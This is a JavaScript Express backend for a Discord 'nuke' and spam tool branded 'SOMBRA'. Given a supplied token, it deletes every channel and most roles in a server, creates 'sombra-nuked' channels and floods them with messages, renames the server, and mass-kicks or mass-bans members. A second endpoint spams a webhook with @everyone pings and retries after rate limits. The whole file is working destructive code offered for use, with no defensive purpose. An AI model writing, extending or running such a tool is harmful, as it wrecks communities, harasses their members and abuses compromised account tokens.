const express = require('express');
const cors = require('cors');
const axios = require('axios');

const app = express();
app.use(cors());
app.use(express.json());

const BASE_URL = 'https://discord.com/api/v10';
const sleep = (ms) => new Promise(r => setTimeout(r, ms));
const chunk = (arr, size) => arr.length ? [arr.slice(0, size), ...chunk(arr.slice(size), size)] : [];

let spamState = { active: false, sent: 0 };

app.post('/api/nuke', async (req, res) => {
    const { token, guildId, channelCount, messagesPerChannel, message, serverName, serverDescription, roles, massKick, massBan, deleteRoles } = req.body;
    const headers = { Authorization: token };

    try {
        // 1. DELETE ALL CHANNELS
        const channelsRes = await axios.get(`${BASE_URL}/guilds/${guildId}/channels`, { headers }).catch(() => ({ data: [] }));
        const channels = channelsRes.data;
        const chkChannels = chunk(channels, 5);
        for (const c of chkChannels) {
            await Promise.all(c.map(ch => axios.delete(`${BASE_URL}/channels/${ch.id}`, { headers }).catch(() => {})));
        }

        // 2. CREATE NEW CHANNELS
        let createdChannels = [];
        if (channelCount > 0) {
            const createPromises = [];
            for (let i = 1; i <= channelCount; i++) {
                createPromises.push(
                    axios.post(`${BASE_URL}/guilds/${guildId}/channels`, { name: `sombra-nuked-${i}`, type: 0 }, { headers }).catch(() => null)
                );
            }
            createdChannels = (await Promise.all(createPromises)).filter(c => c && c.data).map(c => c.data);
        }

        // 3. SPAM MESSAGES IN NEW CHANNELS
        if (messagesPerChannel > 0 && message) {
            const msgPromises = [];
            for (const ch of createdChannels) {
                for (let i = 0; i < messagesPerChannel; i++) {
                    msgPromises.push(axios.post(`${BASE_URL}/channels/${ch.id}/messages`, { content: message }, { headers }).catch(() => {}));
                }
            }
            await Promise.all(msgPromises);
        }

        // 4. DELETE ALL ROLES
        if (deleteRoles) {
            const rolesRes = await axios.get(`${BASE_URL}/guilds/${guildId}/roles`, { headers }).catch(() => ({ data: [] }));
            await Promise.all(rolesRes.data.map(r => {
                if (r.name !== '@everyone' && !r.managed) {
                    return axios.delete(`${BASE_URL}/guilds/${guildId}/roles/${r.id}`, { headers }).catch(() => {});
                }
                return Promise.resolve();
            }));
        }

        // 5. CREATE NEW ROLES
        if (roles && roles.length > 0) {
            await Promise.all(roles.map(roleName => {
                if (roleName.trim()) {
                    return axios.post(`${BASE_URL}/guilds/${guildId}/roles`, { name: roleName, color: 0xff0033, hoist: true }, { headers }).catch(() => {});
                }
                return Promise.resolve();
            }));
        }

        // 6. UPDATE SERVER NAME & DESCRIPTION
        const patchData = {};
        if (serverName) patchData.name = serverName;
        if (serverDescription) patchData.description = serverDescription;

        if (Object.keys(patchData).length > 0) {
            await axios.patch(`${BASE_URL}/guilds/${guildId}`, patchData, { headers }).catch(() => {});
        }

        // 7. MASS KICK / MASS BAN
        if (massKick || massBan) {
            const membersRes = await axios.get(`${BASE_URL}/guilds/${guildId}/members?limit=1000`, { headers }).catch(() => ({ data: [] }));
            const members = membersRes.data;
            const chkMembers = chunk(members, 3);
            for (const m of chkMembers) {
                await Promise.all(m.map(member => {
                    if (massBan) {
                        return axios.put(`${BASE_URL}/guilds/${guildId}/bans/${member.user.id}`, { delete_message_days: 7 }, { headers }).catch(() => {});
                    } else if (massKick) {
                        return axios.delete(`${BASE_URL}/guilds/${guildId}/members/${member.user.id}`, { headers }).catch(() => {});
                    }
                    return Promise.resolve();
                }));
            }
        }

        res.json({ success: true, message: 'NUKE EXECUTED SUCCESSFULLY.' });
    } catch (error) {
        res.status(500).json({ success: false, error: error.response ? error.response.data : error.message });
    }
});

app.post('/api/spam/start', async (req, res) => {
    const { url, name, avatar, message, amount, pingEveryone, pingHere } = req.body;
    
    if (spamState.active) return res.status(400).json({ error: 'Spam is already active.' });

    spamState = { active: true, sent: 0 };
    res.json({ success: true, message: 'Spam started.' });

    (async () => {
        let content = message;
        if (pingEveryone) content = '@everyone ' + content;
        if (pingHere) content = '@here ' + content;

        const CONCURRENT_LIMIT = 15;

        while (spamState.active && spamState.sent < amount) {
            const batch = [];
            for (let i = 0; i < CONCURRENT_LIMIT && spamState.sent + i < amount; i++) {
                batch.push(
                    axios.post(url + '?wait=true', {
                        username: name || 'SOMBRA',
                        avatar_url: avatar || undefined,
                        content: content,
                        allowed_mentions: { parse: ['everyone', 'roles', 'users'] }
                    })
                    .then(() => { spamState.sent++; })
                    .catch((e) => {
                        if (e.response && e.response.status === 429) {
                            const wait = (e.response.data.retry_after || 0.5) * 1000;
                            return sleep(wait).then(() => {
                                return axios.post(url + '?wait=true', {
                                    username: name, avatar_url: avatar, content: content, allowed_mentions: { parse: ['everyone', 'roles', 'users'] }
                                }).then(() => { spamState.sent++; }).catch(() => {});
                            });
                        }
                        spamState.sent++;
                    })
                );
            }
            await Promise.allSettled(batch);
            await sleep(100); 
        }
        spamState.active = false;
    })();
});

app.post('/api/spam/stop', (req, res) => {
    if (!spamState.active) return res.status(400).json({ error: 'Spam is not active.' });
    spamState.active = false;
    res.json({ success: true, message: 'Spam stopped.' });
});

app.listen(3000, () => console.log('SOMBRA BACKEND RUNNING ON PORT 3000'));